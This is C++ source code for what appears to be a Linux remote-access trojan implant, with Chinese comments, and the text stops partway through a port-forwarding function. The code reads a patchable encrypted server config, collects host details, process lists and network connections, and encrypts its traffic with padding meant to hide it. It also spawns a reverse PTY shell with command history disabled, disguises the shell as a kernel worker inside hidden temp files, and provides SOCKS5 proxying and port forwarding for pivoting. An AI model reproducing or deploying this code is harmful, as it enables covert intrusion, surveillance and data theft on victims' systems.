#include "../Common/protocol.h"
#include "rc4.h"
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/socket.h>
#include <sys/select.h>
#include <sys/time.h>
#include <sys/stat.h>
#include <netinet/in.h>
#include <netinet/tcp.h>
#include <arpa/inet.h>
#include <signal.h>
#include <time.h>
#include <sys/utsname.h>
#include <sys/wait.h>
#include <pty.h>
#include <termios.h>
#include <fcntl.h>
#include <pwd.h>
#include <grp.h>
#include <dirent.h>
#include <errno.h>
#include <limits.h>
#include <sys/prctl.h>
#include <sys/mman.h>
#include <sys/statvfs.h>
#include <map>
#include <vector>
#include <pthread.h>
#include <netdb.h>

#ifndef MFD_CLOEXEC
#define MFD_CLOEXEC 0x0001U
#endif

// memfd_create的系统调用号（如果libc不支持）
#ifndef __NR_memfd_create
#if defined(__x86_64__)
#define __NR_memfd_create 319
#elif defined(__i386__)
#define __NR_memfd_create 356
#elif defined(__aarch64__)
#define __NR_memfd_create 279
#elif defined(__mips__) && defined(_MIPS_SIM) && _MIPS_SIM == _MIPS_SIM_ABI64
#define __NR_memfd_create 5314
#elif defined(__mips__)
#define __NR_memfd_create 4354
#else
#define __NR_memfd_create 319
#endif
#endif

static inline int my_memfd_create(const char *name, unsigned int flags) {
    return syscall(__NR_memfd_create, name, flags);
}

// ==================== 配置区域（可被Patch） ====================
// 格式: SERVER1|SERVER2|SERVER3:KEY:PROCNAME:RETRY_MIN:RETRY_MAX （RC4加密，密钥: RC4_KEY）
// 每个SERVER格式: IP:PORT 或 DOMAIN:PORT
// RETRY_MIN/RETRY_MAX: 重连延迟范围（秒），例如 5:15 表示5-15秒随机延迟
// 占位符: 1024字节的 AAAABBBBCCCCDDDD 循环填充（1023字符+\0）
const char CONFIG_DATA[1024] = 
    "AAAABBBBCCCCDDDDAAAABBBBCCCCDDDDAAAABBBBCCCCDDDDAAAABBBBCCCCDDDD"  // 64
    "AAAABBBBCCCCDDDDAAAABBBBCCCCDDDDAAAABBBBCCCCDDDDAAAABBBBCCCCDDDD"  // 64
    "AAAABBBBCCCCDDDDAAAABBBBCCCCDDDDAAAABBBBCCCCDDDDAAAABBBBCCCCDDDD"  // 64
    "AAAABBBBCCCCDDDDAAAABBBBCCCCDDDDAAAABBBBCCCCDDDDAAAABBBBCCCCDDDD"  // 64
    "AAAABBBBCCCCDDDDAAAABBBBCCCCDDDDAAAABBBBCCCCDDDDAAAABBBBCCCCDDDD"  // 64
    "AAAABBBBCCCCDDDDAAAABBBBCCCCDDDDAAAABBBBCCCCDDDDAAAABBBBCCCCDDDD"  // 64
    "AAAABBBBCCCCDDDDAAAABBBBCCCCDDDDAAAABBBBCCCCDDDDAAAABBBBCCCCDDDD"  // 64
    "AAAABBBBCCCCDDDDAAAABBBBCCCCDDDDAAAABBBBCCCCDDDDAAAABBBBCCCCDDDD"  // 64
    "AAAABBBBCCCCDDDDAAAABBBBCCCCDDDDAAAABBBBCCCCDDDDAAAABBBBCCCCDDDD"  // 64
    "AAAABBBBCCCCDDDDAAAABBBBCCCCDDDDAAAABBBBCCCCDDDDAAAABBBBCCCCDDDD"  // 64
    "AAAABBBBCCCCDDDDAAAABBBBCCCCDDDDAAAABBBBCCCCDDDDAAAABBBBCCCCDDDD"  // 64
    "AAAABBBBCCCCDDDDAAAABBBBCCCCDDDDAAAABBBBCCCCDDDDAAAABBBBCCCCDDDD"  // 64
    "AAAABBBBCCCCDDDDAAAABBBBCCCCDDDDAAAABBBBCCCCDDDDAAAABBBBCCCCDDDD"  // 64
    "AAAABBBBCCCCDDDDAAAABBBBCCCCDDDDAAAABBBBCCCCDDDDAAAABBBBCCCCDDDD"  // 64
    "AAAABBBBCCCCDDDDAAAABBBBCCCCDDDDAAAABBBBCCCCDDDDAAAABBBBCCCCDDDD"  // 64
    "AAAABBBBCCCCDDDDAAAABBBBCCCCDDDDAAAABBBBCCCCDDDDAAABBBBCCCCDDDD"; // 63

// RC4密钥（可被Patch）- 16字节占位符
const uint8_t RC4_KEY[16] = {
    'X', 'X', 'X', 'X', 'X', 'X', 'X', 'X',
    'Y', 'Y', 'Y', 'Y', 'Y', 'Y', 'Y', 'Y'
};
// ==============================================================

// 服务器配置结构
struct ServerConfig {
    char host[128];  // IP或域名
    uint16_t port;
};

int g_running = 1;
int g_sock = -1;
int g_shell_master = -1;
pid_t g_shell_pid = -1;
char g_comm_key[64] = {0}; // 通讯密钥

// 重连配置
int g_reconnect_delay_min = 5;   // 最小重连延迟（秒）
int g_reconnect_delay_max = 15;  // 最大重连延迟（秒）

// 端口转发相关
struct ForwardConnection {
    uint32_t conn_id;
    int sock;
    uint32_t tunnel_id;
};

struct ForwardTunnel {
    uint32_t tunnel_id;
    uint8_t type;  // 0=Local, 1=Remote
    int listen_sock;
    char target_host[256];
    uint16_t target_port;
    std::map<uint32_t, ForwardConnection*> connections;
};

std::map<uint32_t, ForwardTunnel*> g_forward_tunnels;

// SOCKS5代理相关
struct Socks5Connection {
    uint32_t conn_id;
    int sock;
    uint32_t proxy_id;
};

struct Socks5Proxy {
    uint32_t proxy_id;
    std::map<uint32_t, Socks5Connection*> connections;
};

std::map<uint32_t, Socks5Proxy*> g_socks5_proxies;

// ==================== 系统信息收集 ====================

// 前向声明
int send_packet(int sock, uint8_t type, const void* data, uint32_t len);

// 收集系统信息
void collect_system_info(SysInfoPacket* info) {
    // CPU信息
    FILE* fp = fopen("/proc/cpuinfo", "r");
    if (fp) {
        char line[256];
        info->cpu_cores = 0;
        while (fgets(line, sizeof(line), fp)) {
            if (strncmp(line, "processor", 9) == 0) {
                info->cpu_cores++;
            } else if (strncmp(line, "model name", 10) == 0 && strlen(info->cpu_model) == 0) {
                char* colon = strchr(line, ':');
                if (colon) {
                    colon += 2; // 跳过": "
                    strncpy(info->cpu_model, colon, sizeof(info->cpu_model) - 1);
                    // 移除换行符
                    char* newline = strchr(info->cpu_model, '\n');
                    if (newline) *newline = '\0';
                }
            }
        }
        fclose(fp);
    }
    
    // 内存信息 (从/proc/meminfo读取，单位KB)
    fp = fopen("/proc/meminfo", "r");
    if (fp) {
        char line[256];
        while (fgets(line, sizeof(line), fp)) {
            if (strncmp(line, "MemTotal:", 9) == 0) {
                sscanf(line + 9, "%lu", &info->mem_total);
            } else if (strncmp(line, "MemAvailable:", 13) == 0) {
                sscanf(line + 13, "%lu", &info->mem_available);
            } else if (strncmp(line, "MemFree:", 8) == 0) {
                sscanf(line + 8, "%lu", &info->mem_free);
            }
        }
        fclose(fp);
    }
    
    // 磁盘信息 (根分区)
    struct statvfs vfs;
    if (statvfs("/", &vfs) == 0) {
        info->disk_total = (vfs.f_blocks * vfs.f_frsize) / 1024;
        info->disk_available = (vfs.f_bavail * vfs.f_frsize) / 1024;
    }
    
    // 权限检查
    info->is_root = (getuid() == 0) ? 1 : 0;
    
    // 网络接口IP列表
    info->ip_addresses[0] = '\0';
    fp = popen("ip -4 addr show | grep inet | awk '{print $2}' | cut -d'/' -f1", "r");
    if (fp) {
        char ip[64];
        int first = 1;
        while (fgets(ip, sizeof(ip), fp)) {
            // 移除换行符
            char* newline = strchr(ip, '\n');
            if (newline) *newline = '\0';
            
            if (!first) {
                strncat(info->ip_addresses, ", ", sizeof(info->ip_addresses) - strlen(info->ip_addresses) - 1);
            }
            strncat(info->ip_addresses, ip, sizeof(info->ip_addresses) - strlen(info->ip_addresses) - 1);
            first = 0;
        }
        pclose(fp);
    }
    
    // 内核版本
    struct utsname un;
    if (uname(&un) == 0) {
        snprintf(info->kernel_version, sizeof(info->kernel_version), "%s %s", un.sysname, un.release);
    }
}

// 发送进程列表
void send_process_list(int sock) {
    std::vector<ProcessItem> processes;
    
    // 遍历/proc目录获取进程信息
    DIR* proc_dir = opendir("/proc");
    if (!proc_dir) return;
    
    struct dirent* entry;
    while ((entry = readdir(proc_dir)) != NULL) {
        // 只处理数字目录（进程ID）
        if (entry->d_type != DT_DIR) continue;
        
        int pid = atoi(entry->d_name);
        if (pid <= 0) continue;
        
        ProcessItem proc;
        memset(&proc, 0, sizeof(proc));
        proc.pid = pid;
        
        // 读取进程状态
        char stat_path[256];
        snprintf(stat_path, sizeof(stat_path), "/proc/%d/status", pid);
        FILE* fp = fopen(stat_path, "r");
        if (fp) {
            char line[256];
            while (fgets(line, sizeof(line), fp)) {
                if (strncmp(line, "Name:", 5) == 0) {
                    sscanf(line + 5, "%s", proc.name);
                } else if (strncmp(line, "PPid:", 5) == 0) {
                    sscanf(line + 5, "%u", &proc.ppid);
                } else if (strncmp(line, "Uid:", 4) == 0) {
                    uid_t uid;
                    sscanf(line + 4, "%u", &uid);
                    struct passwd* pw = getpwuid(uid);
                    if (pw) {
                        strncpy(proc.user, pw->pw_name, sizeof(proc.user) - 1);
                    }
                }
            }
            fclose(fp);
        }
        
        // 读取命令行
        snprintf(stat_path, sizeof(stat_path), "/proc/%d/cmdline", pid);
        fp = fopen(stat_path, "r");
        if (fp) {
            char cmdline[256];
            size_t len = fread(cmdline, 1, sizeof(cmdline) - 1, fp);
            if (len > 0) {
                cmdline[len] = '\0';
                // 将\0替换为空格
                for (size_t i = 0; i < len; i++) {
                    if (cmdline[i] == '\0') cmdline[i] = ' ';
                }
                strncpy(proc.name, cmdline, sizeof(proc.name) - 1);
            }
            fclose(fp);
        }
        
        // CPU和内存占用率（简化版，不计算）
        proc.cpu_percent = 0.0f;
        proc.mem_percent = 0.0f;
        
        processes.push_back(proc);
    }
    closedir(proc_dir);
    
    // 发送进程列表
    uint32_t count = processes.size();
    size_t total_size = sizeof(ProcessListPacket) + count * sizeof(ProcessItem);
    uint8_t* buffer = (uint8_t*)malloc(total_size);
    if (buffer) {
        ProcessListPacket* pkt = (ProcessListPacket*)buffer;
        pkt->count = count;
        memcpy(buffer + sizeof(ProcessListPacket), processes.data(), count * sizeof(ProcessItem));
        send_packet(sock, PKT_PROCESS_LIST_RESP, buffer, total_size);
        free(buffer);
    }
}

// 发送网络连接列表
void send_netstat_list(int sock) {
    std::vector<NetStatItem> connections;
    
    // 读取TCP连接
    FILE* fp = fopen("/proc/net/tcp", "r");
    if (fp) {
        char line[512];
        fgets(line, sizeof(line), fp); // 跳过标题行
        
        while (fgets(line, sizeof(line), fp)) {
            NetStatItem item;
            memset(&item, 0, sizeof(item));
            strcpy(item.proto, "tcp");
            
            unsigned long local_addr, remote_addr;
            unsigned int local_port, remote_port, state, inode;
            
            sscanf(line, "%*d: %lx:%x %lx:%x %x %*x:%*x %*x:%*x %*x %*d %*d %u",
                   &local_addr, &local_port, &remote_addr, &remote_port, &state, &inode);
            
            // 转换地址为可读格式 (小端序)
            snprintf(item.local_addr, sizeof(item.local_addr), "%lu.%lu.%lu.%lu:%u",
                    (local_addr) & 0xFF, (local_addr >> 8) & 0xFF,
                    (local_addr >> 16) & 0xFF, (local_addr >> 24) & 0xFF, local_port);
            
            snprintf(item.remote_addr, sizeof(item.remote_addr), "%lu.%lu.%lu.%lu:%u",
                    (remote_addr) & 0xFF, (remote_addr >> 8) & 0xFF,
                    (remote_addr >> 16) & 0xFF, (remote_addr >> 24) & 0xFF, remote_port);
            
            // 状态转换
            switch (state) {
                case 1: strcpy(item.state, "ESTABLISHED"); break;
                case 2: strcpy(item.state, "SYN_SENT"); break;
                case 3: strcpy(item.state, "SYN_RECV"); break;
                case 10: strcpy(item.state, "LISTEN"); break;
                default: snprintf(item.state, sizeof(item.state), "UNKNOWN(%u)", state); break;
            }
            
            item.pid = 0; // 简化：不查找PID
            strcpy(item.program, "?");
            
            connections.push_back(item);
        }
        fclose(fp);
    }
    
    // 发送连接列表
    uint32_t count = connections.size();
    size_t total_size = sizeof(NetStatPacket) + count * sizeof(NetStatItem);
    uint8_t* buffer = (uint8_t*)malloc(total_size);
    if (buffer) {
        NetStatPacket* pkt = (NetStatPacket*)buffer;
        pkt->count = count;
        memcpy(buffer + sizeof(NetStatPacket), connections.data(), count * sizeof(NetStatItem));
        send_packet(sock, PKT_NETSTAT_RESP, buffer, total_size);
        free(buffer);
    }
}

void signal_handler(int sig) {
    g_running = 0;
    if (g_sock >= 0) close(g_sock);
    if (g_shell_master >= 0) close(g_shell_master);
    if (g_shell_pid > 0) kill(g_shell_pid, SIGTERM);
}

int send_packet(int sock, uint8_t type, const void* data, uint32_t len) {
    PacketHeader hdr;
    hdr.magic = 0x52415443;
    hdr.type = type;
    hdr.length = len;
    
    // 随机填充长度 (0-255字节，用于流量混淆)
    hdr.padding = rand() % 256;
    
    // 发送头部
    if (send(sock, &hdr, sizeof(hdr), 0) != sizeof(hdr)) return -1;
    
    // 加密并发送数据
    if (len > 0 && data) {
        uint8_t* encrypted = (uint8_t*)malloc(len);
        if (!encrypted) return -1;
        
        // 使用RC4加密
        if (strlen(g_comm_key) > 0) {
            rc4_crypt((uint8_t*)g_comm_key, strlen(g_comm_key), 
                     (const uint8_t*)data, encrypted, len);
        } else {
            memcpy(encrypted, data, len);
        }
        
        // 循环发送
        uint32_t sent = 0;
        while (sent < len) {
            int n = send(sock, encrypted + sent, len - sent, 0);
            if (n <= 0) {
                free(encrypted);
                return -1;
            }
            sent += n;
        }
        free(encrypted);
    }
    
    // 发送随机填充数据 (流量混淆)
    if (hdr.padding > 0) {
        uint8_t* padding = (uint8_t*)malloc(hdr.padding);
        if (padding) {
            // 生成随机数据
            for (int i = 0; i < hdr.padding; i++) {
                padding[i] = rand() % 256;
            }
            send(sock, padding, hdr.padding, 0); // 忽略错误
            free(padding);
        }
    }
    
    return 0;
}

int recv_packet(int sock, PacketHeader* hdr, char* buf, uint32_t buf_size, int timeout_ms) {
    fd_set fds;
    FD_ZERO(&fds);
    FD_SET(sock, &fds);
    
    struct timeval tv;
    tv.tv_sec = timeout_ms / 1000;
    tv.tv_usec = (timeout_ms % 1000) * 1000;
    
    if (select(sock + 1, &fds, NULL, NULL, &tv) <= 0) return 0;
    
    if (recv(sock, hdr, sizeof(*hdr), 0) != sizeof(*hdr)) return -1;
    if (hdr->magic != 0x52415443) return -1;
    
    if (hdr->length > 0) {
        if (hdr->length > buf_size) return -1;
        
        uint8_t* encrypted = (uint8_t*)malloc(hdr->length);
        if (!encrypted) return -1;
        
        // 循环接收
        uint32_t received = 0;
        while (received < hdr->length) {
            int n = recv(sock, encrypted + received, hdr->length - received, 0);
            if (n <= 0) {
                free(encrypted);
                return -1;
            }
            received += n;
        }
        
        // 使用RC4解密
        if (strlen(g_comm_key) > 0) {
            rc4_crypt((uint8_t*)g_comm_key, strlen(g_comm_key), 
                     encrypted, (uint8_t*)buf, hdr->length);
        } else {
            memcpy(buf, encrypted, hdr->length);
        }
        
        free(encrypted);
        buf[hdr->length] = 0;
    }
    
    // 跳过填充数据 (流量混淆)
    if (hdr->padding > 0) {
        uint8_t* padding = (uint8_t*)malloc(hdr->padding);
        if (padding) {
            uint16_t received = 0;
            while (received < hdr->padding) {
                int n = recv(sock, padding + received, hdr->padding - received, 0);
                if (n <= 0) {
                    free(padding);
                    return 1; // 数据已接收，只是填充接收失败，不算错误
                }
                received += n;
            }
            free(padding);
        }
    }
    
    return 1;
}

int start_shell(const char* shell_cmd, int use_memfd, const char* fake_name = "[kworker/0:0]") {
    if (g_shell_pid > 0) {
        return -1;
    }
    
    char temp_path[256] = {0};
    
    // 如果使用memfd模式，使用临时文件方式（更隐蔽）
    if (use_memfd) {
        // 读取shell文件到内存
        FILE* fp = fopen(shell_cmd, "rb");
        if (!fp) {
            return -1;
        }
        
        fseek(fp, 0, SEEK_END);
        long fsize = ftell(fp);
        fseek(fp, 0, SEEK_SET);
        
        if (fsize <= 0 || fsize > 10*1024*1024) { // 限制10MB
            fclose(fp);
            return -1;
        }
        
        char* file_data = (char*)malloc(fsize);
        if (!file_data) {
            fclose(fp);
            return -1;
        }
        
        size_t nread = fread(file_data, 1, fsize, fp);
        fclose(fp);
        
        if (nread != (size_t)fsize) {
            free(file_data);
            return -1;
        }
        
        // 创建临时文件在 /dev/shm（内存文件系统）或 /tmp
        // 使用随机名称，看起来像系统文件
        const char* tmp_dirs[] = {"/dev/shm", "/tmp", "/var/tmp"};
        const char* tmp_names[] = {".systemd-private", ".X11-unix-", ".ICE-unix-"};
        
        for (int i = 0; i < 3 && temp_path[0] == '\0'; i++) {
            snprintf(temp_path, sizeof(temp_path), "%s/%s%d", 
                    tmp_dirs[i % 3], tmp_names[i % 3], (int)getpid());
            
            int tmp_fd = open(temp_path, O_CREAT | O_WRONLY | O_EXCL, 0700);
            if (tmp_fd >= 0) {
                if (write(tmp_fd, file_data, fsize) == fsize) {
                    close(tmp_fd);
                    break;
                } else {
                    close(tmp_fd);
                    unlink(temp_path);
                    temp_path[0] = '\0';
                }
            } else {
                temp_path[0] = '\0';
            }
        }
        
        free(file_data);
        
        if (temp_path[0] == '\0') {
            return -1;
        }
    }
    
    struct termios tios;
    memset(&tios, 0, sizeof(tios));
    
    // 输入模式：转换回车为换行
    tios.c_iflag = ICRNL | IXON;
    
    // 输出模式：简单输出，不做特殊处理
    tios.c_oflag = OPOST;
    
    // 控制模式
    tios.c_cflag = CS8 | CREAD | CLOCAL;
    
    // 本地模式：行模式、回显
    tios.c_lflag = ISIG | ICANON | ECHO | ECHOE | ECHOK;
    
    // 控制字符
    tios.c_cc[VEOF] = 4;      // Ctrl+D
    tios.c_cc[VERASE] = 127;  // Backspace
    tios.c_cc[VINTR] = 3;     // Ctrl+C
    tios.c_cc[VKILL] = 21;    // Ctrl+U
    tios.c_cc[VQUIT] = 28;    // Ctrl+backslash
    tios.c_cc[VSUSP] = 26;    // Ctrl+Z
    
    cfsetispeed(&tios, B38400);
    cfsetospeed(&tios, B38400);
    
    struct winsize ws;
    ws.ws_row = 40;
    ws.ws_col = 120;
    ws.ws_xpixel = 0;
    ws.ws_ypixel = 0;
    
    g_shell_pid = forkpty(&g_shell_master, NULL, &tios, &ws);
    
    if (g_shell_pid < 0) {
        if (use_memfd && temp_path[0] != '\0') {
            unlink(temp_path);
        }
        return -1;
    }
    
    if (g_shell_pid == 0) {
        // 子进程 - 设置为哑终端，禁用ANSI颜色
        setenv("TERM", "dumb", 1);
        setenv("PS1", "[\\u@\\h \\W]\\$ ", 1);
        unsetenv("LS_COLORS");
        unsetenv("GREP_COLOR");
        unsetenv("GREP_COLORS");
        
        // 禁用命令历史记录
        unsetenv("HISTFILE");
        setenv("HISTSIZE", "0", 1);
        setenv("HISTFILESIZE", "0", 1);
        
        if (use_memfd && temp_path[0] != '\0') {
            // MemFD模式：使用临时文件执行
            char* argv[2];
            argv[0] = (char*)fake_name;
            argv[1] = NULL;  // 不显示任何参数
            
            // 执行临时文件
            execl(temp_path, fake_name, (char*)NULL);
            // 如果execl失败，尝试使用环境变量
            char* envp[] = {
                (char*)"TERM=dumb",
                (char*)"PS1=[\\u@\\h \\W]\\$ ",
                (char*)"HISTSIZE=0",
                (char*)"HISTFILESIZE=0",
                (char*)"PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin",
                NULL
            };
            execve(temp_path, argv, envp);
        } else {
            // 正常模式：使用真实shell路径和-i参数
            char* argv[3];
            argv[0] = (char*)shell_cmd;
            argv[1] = (char*)"-i";
            argv[2] = NULL;
            execvp(argv[0], argv);
        }
        exit(1);
    }
    
    // 父进程立即删除临时文件（子进程已经加载到内存）
    if (use_memfd && temp_path[0] != '\0') {
        usleep(10000); // 等待10ms确保子进程已execve
        unlink(temp_path);
    }
    
    // 设置非阻塞
    int flags = fcntl(g_shell_master, F_GETFL, 0);
    fcntl(g_shell_master, F_SETFL, flags | O_NONBLOCK);
    
    return 0;
}

void stop_shell() {
    if (g_shell_pid > 0) {
        kill(g_shell_pid, SIGTERM);
        usleep(100000); // 等待100ms
        waitpid(g_shell_pid, NULL, WNOHANG);
        g_shell_pid = -1;
    }
    if (g_shell_master >= 0) {
        close(g_shell_master);
        g_shell_master = -1;
    }
}

// ==================== SOCKS5代理功能 ====================

// 前向声明
int connect_to_target(const char* host, uint16_t port);

void handle_socks5_start(uint32_t proxy_id) {
    Socks5Proxy* proxy = new Socks5Proxy;
    proxy->proxy_id = proxy_id;
    g_socks5_proxies[proxy_id] = proxy;
}

void handle_socks5_stop(uint32_t proxy_id) {
    auto it = g_socks5_proxies.find(proxy_id);
    if (it == g_socks5_proxies.end()) return;
    
    Socks5Proxy* proxy = it->second;
    
    // 关闭所有连接
    for (auto& conn_pair : proxy->connections) {
        close(conn_pair.second->sock);
        delete conn_pair.second;
    }
    proxy->connections.clear();
    
    delete proxy;
    g_socks5_proxies.erase(it);
}

void handle_socks5_connect(Socks5ConnectPacket* pkt) {
    auto it = g_socks5_proxies.find(pkt->proxy_id);
    if (it == g_socks5_proxies.end()) {
        // 通知服务端连接失败
        Socks5ClosePacket close_pkt;
        close_pkt.proxy_id = pkt->proxy_id;
        close_pkt.conn_id = pkt->conn_id;
        send_packet(g_sock, PKT_SOCKS5_CLOSE, &close_pkt, sizeof(close_pkt));
        return;
    }
    
    Socks5Proxy* proxy = it->second;
    
    // 连接到目标
    int target_sock = -1;
    
    if (pkt->addr_type == 0x01 || pkt->addr_type == 0x03) {
        target_sock = connect_to_target(pkt->target_addr, pkt->target_port);
    }
    
    // 回复连接结果（包含完整信息）
    struct {
        uint32_t proxy_id;
        uint32_t conn_id;
        uint8_t result;  // 0=成功, 1=失败
    } response;
    
    response.proxy_id = pkt->proxy_id;
    response.conn_id = pkt->conn_id;
    response.result = (target_sock >= 0) ? 0 : 1;
    
    send_packet(g_sock, PKT_SOCKS5_CONNECT, &response, sizeof(response));
    
    if (target_sock < 0) {
        return;
    }
    
    // 保存连接
    Socks5Connection* conn = new Socks5Connection;
    conn->conn_id = pkt->conn_id;
    conn->sock = target_sock;
    conn->proxy_id = pkt->proxy_id;
    proxy->connections[conn->conn_id] = conn;
}

void handle_socks5_data(uint32_t proxy_id, uint32_t conn_id, const uint8_t* data, uint32_t len) {
    auto proxy_it = g_socks5_proxies.find(proxy_id);
    if (proxy_it == g_socks5_proxies.end()) return;
    
    Socks5Proxy* proxy = proxy_it->second;
    auto conn_it = proxy->connections.find(conn_id);
    if (conn_it == proxy->connections.end()) return;
    
    Socks5Connection* conn = conn_it->second;
    
    // 发送数据到目标socket
    send(conn->sock, data, len, 0);
}

void handle_socks5_close(uint32_t proxy_id, uint32_t conn_id) {
    auto proxy_it = g_socks5_proxies.find(proxy_id);
    if (proxy_it == g_socks5_proxies.end()) return;
    
    Socks5Proxy* proxy = proxy_it->second;
    auto conn_it = proxy->connections.find(conn_id);
    if (conn_it == proxy->connections.end()) return;
    
    Socks5Connection* conn = conn_it->second;
    close(conn->sock);
    delete conn;
    proxy->connections.erase(conn_id);
}

// 检查SOCKS5连接的socket
void check_socks5_sockets() {
    for (auto& proxy_pair : g_socks5_proxies) {
        Socks5Proxy* proxy = proxy_pair.second;
        
        for (auto& conn_pair : proxy->connections) {
            Socks5Connection* conn = conn_pair.second;
            
            fd_set rfds;
            struct timeval tv = {0, 0};
            FD_ZERO(&rfds);
            FD_SET(conn->sock, &rfds);
            
            if (select(conn->sock + 1, &rfds, NULL, NULL, &tv) > 0) {
                uint8_t buf[8192];
                int n = recv(conn->sock, buf, sizeof(buf), 0);
                
                if (n <= 0) {
                    // 连接关闭
                    Socks5ClosePacket pkt;
                    pkt.proxy_id = conn->proxy_id;
                    pkt.conn_id = conn->conn_id;
                    send_packet(g_sock, PKT_SOCKS5_CLOSE, &pkt, sizeof(pkt));
                    
                    close(conn->sock);
                    delete conn;
                    proxy->connections.erase(conn->conn_id);
                    break;
                } else {
                    // 转发数据到服务端
                    uint8_t* packet_buf = (uint8_t*)malloc(sizeof(Socks5DataPacket) + n);
                    Socks5DataPacket* data_pkt = (Socks5DataPacket*)packet_buf;
                    data_pkt->proxy_id = conn->proxy_id;
                    data_pkt->conn_id = conn->conn_id;
                    data_pkt->data_len = n;
                    memcpy(packet_buf + sizeof(Socks5DataPacket), buf, n);
                    
                    send_packet(g_sock, PKT_SOCKS5_DATA, packet_buf, sizeof(Socks5DataPacket) + n);
                    free(packet_buf);
                }
            }
        }
    }
}

// ==================== 端口转发功能 ====================

// 连接到目标主机
int connect_to_target(const char* host, uint16_t port) {
    int sock = socket(AF_INET, SOCK_STREAM, 0);
    if (sock < 0) return -1;
    
    // 解析主机名
    struct hostent* he = gethostbyname(host);
    if (!he) {
        close(sock);
        return -1;
    }
    
    struct sockaddr_in addr;
    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_port = htons(port);
    memcpy(&addr.sin_addr, he->h_addr_list[0], he->h_length);
    
    // 设置非阻塞
    int flags = fcntl(sock, F_GETFL, 0);
    fcntl(sock, F_SETFL, flags | O_NONBLOCK);
    
    // 连接（非阻塞）
    connect(sock, (struct sockaddr*)&addr, sizeof(addr));
    
    // 等待连接完成（5秒超时）
    fd_set wfds;
    struct timeval tv;
    FD_ZERO(&wfds);
    FD_SET(sock, &wfds);
    tv.tv_sec = 5;
    tv.tv_usec = 0;
    
    if (select(sock + 1, NULL, &wfds, NULL, &tv) <= 0) {
        close(sock);
        return -1;
    }
    
    // 检查连接状态
    int error = 0;
    socklen_t len = sizeof(error);
    if (getsockopt(sock, SOL_SOCKET, SO_ERROR, &error, &len) < 0 || error != 0) {
        close(sock);
        return -1;
    }
    
    // 设置回阻塞模式
    fcntl(sock, F_SETFL, flags);
    
    // 禁用Nagle算法
    int flag = 1;
    setsockopt(sock, IPPROTO_TCP, TCP_NODELAY, &flag, sizeof(flag));
    
    return sock;
}

// 处理Remote Forward的新连接（客户端监听）
void* remote_forward_accept_thread(void* arg) {
    ForwardTunnel* tunnel = (ForwardTunnel*)arg;
    
    while (g_running) {
        fd_set rfds;
        struct timeval tv;
        FD_ZERO(&rfds);
        FD_SET(tunnel->listen_sock, &rfds);
        tv.tv_sec = 1;
        tv.tv_usec = 0;
        
        if (select(tunnel->listen_sock + 1, &rfds, NULL, NULL, &tv) <= 0) {
            continue;
        }
        
        struct sockaddr_in client_addr;
        socklen_t addr_len = sizeof(client_addr);
        int client_sock = accept(tunnel->listen_sock, (struct sockaddr*)&client_addr, &addr_len);
        
        if (client_sock < 0) continue;
        
        // 生成连接ID
        static uint32_t next_conn_id = 1;
        uint32_t conn_id = next_conn_id++;
        
        // 保存连接
        ForwardConnection* conn = new ForwardConnection;
        conn->conn_id = conn_id;
        conn->sock = client_sock;
        conn->tunnel_id = tunnel->tunnel_id;
        tunnel->connections[conn_id] = conn;
        
        // 通知服务端有新连接
        PortForwardConnectPacket pkt;
        pkt.tunnel_id = tunnel->tunnel_id;
        pkt.conn_id = conn_id;
        send_packet(g_sock, PKT_PORT_FWD_CONNECT, &pkt, sizeof(pkt));
    }
    
    return NULL;
}

// 启动端口转发
int start_port_forward(PortForwardStartPacket* pkt) {
    ForwardTunnel* tunnel = new ForwardTunnel;
    tunnel->tunnel_id = pkt->tunnel_id;
    tunnel->type = pkt->type;
    strncpy(tunnel->target_host, pkt->target_host, sizeof(tunnel->target_host) - 1);
    tunnel->target_port = pkt->target_port;
    tunnel->listen_sock = -1;
    
    if (pkt->type == 1) {  // Remote Forward（客户端监听）
        // 创建监听socket
        int listen_sock = socket(AF_INET, SOCK_STREAM, 0);
        if (listen_sock < 0) {
            delete tunnel;
            return -1;
        }
        
        int opt = 1;
        setsockopt(listen_sock, SOL_SOCKET, SO_REUSEADDR, &opt, sizeof(opt));
        
        struct sockaddr_in addr;
        memset(&addr, 0, sizeof(addr));
        addr.sin_family = AF_INET;
        addr.sin_addr.s_addr = INADDR_ANY;
        addr.sin_port = htons(pkt->listen_port);
        
        if (bind(listen_sock, (struct sockaddr*)&addr, sizeof(addr)) < 0) {
            close(listen_sock);
            delete tunnel;
            return -1;
        }
        
        if (listen(listen_sock, 10) < 0) {
            close(listen_sock);
            delete tunnel;
            return -1;
        }
        
        tunnel->listen_sock = listen_sock;
        
        // 创建接受连接的线程
        pthread_t thread;
        pthread_create(&thread, NULL, remote_forward_accept_thread, tunnel);
        pthread_detach(thread);
    }
    
    g_forward_tunnels[tunnel->tunnel_id] = tunnel;
    return 0;
}

// 停止端口转发
void stop_port_forward(uint32_t tunnel_id) {
    auto it = g_forward_tunnels.find(tunnel_id);
    if (it == g_forward_tunnels.end()) return;
    
    ForwardTunnel* tunnel = it->second;
    
    // 关闭所有连接
    for (auto& conn_pair : tunnel->connections) {
        close(conn_pair.second->sock);
        delete conn_pair.second;
    }
    tunnel->connections.clear();
    
    // 关闭监听socket
    if (tunnel->listen_sock >= 0) {
        close(tunnel->listen_sock);
    }
    
    delete tunnel;
    g_forward_tunnels.erase(it);
}

// 处理转发连接请求（Local Forward）
void handle_forward_connect(uint32_t tunnel_id, uint32_t conn_id) {
    auto it = g_forward_tunnels.find(tunnel_id);
    if (it == g_forward_tunnels.end()) return;
    
    ForwardTunnel* tunnel = it->second;
    
    // 连接到目标
    int target_sock = connect_to_target(tunnel->target_host, tunnel->target_port);
    if (target_sock < 0) {
        // 连接失败，通知服务端关闭
        PortForwardClosePacket pkt;
        pkt.tunnel_id = tunnel_id;
        pkt.conn_id = conn_id;
        send_packet(g_sock, PKT_PORT_FWD_CLOSE, &pkt, sizeof(pkt));
        return;
    }
    
    // 保存连接
    ForwardConnection* conn = new ForwardConnection;
    conn->conn_id = conn_id;
    conn->sock = target_sock;
    conn->tunnel_id = tunnel_id;
    tunnel->connections[conn_id] = conn;
}

// 处理转发数据
void handle_forward_data(uint32_t tunnel_id, uint32_t conn_id, const uint8_t* data, uint32_t len) {
    auto tunnel_it = g_forward_tunnels.find(tunnel_id);
    if (tunnel_it == g_forward_tunnels.end()) return;
    
    ForwardTunnel* tunnel = tunnel_it->second;
    auto conn_it = tunnel->connections.find(conn_id);
